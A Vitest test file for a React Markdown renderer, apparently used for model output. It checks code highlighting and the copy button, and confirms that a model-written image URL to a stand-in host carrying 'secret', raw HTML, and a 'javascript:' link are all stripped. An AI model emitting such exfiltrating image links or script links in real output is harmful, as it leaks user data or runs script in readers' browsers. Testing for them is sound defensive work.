import { renderToStaticMarkup } from "react-dom/server";
import { expect, test } from "vitest";
import { Markdown } from "@/components/markdown";

const render = (text: string) =>
  renderToStaticMarkup(<Markdown>{text}</Markdown>);

test("highlights a code block and puts the copy button outside its text", () => {
  const html = render("Run `this`:\n\n```ts\nconst a = 1;\n```");

  expect(html).toContain('<span class="hljs-keyword">const</span>');
  // Code in a sentence gets no button.
  expect(html.match(/<button/g)).toHaveLength(1);
  const pre = html.slice(html.indexOf("<pre"), html.indexOf("</pre>"));
  expect(pre.replace(/<[^>]*>/g, "")).toBe("const a = 1;\n");
});

// A language arrives letter by letter in a stream, so "py" may start as "p".
test.each([
  "```\na < b\n```",
  "```no-such-language\na < b\n```",
  "```p\na < b",
])("shows %j without highlighting", (text) => {
  const html = render(text);

  expect(html).toContain("a &lt; b");
  expect(html).not.toContain("hljs-");
});

test("leaves out images, HTML and script links that a model writes", () => {
  const html = render(
    "![x](https://evil.test/?q=secret) <b>bold</b> [link](javascript:alert(1))",
  );

  expect(html).not.toContain("evil.test");
  expect(html).not.toContain("<b>");
  expect(html).not.toContain("javascript:");
});
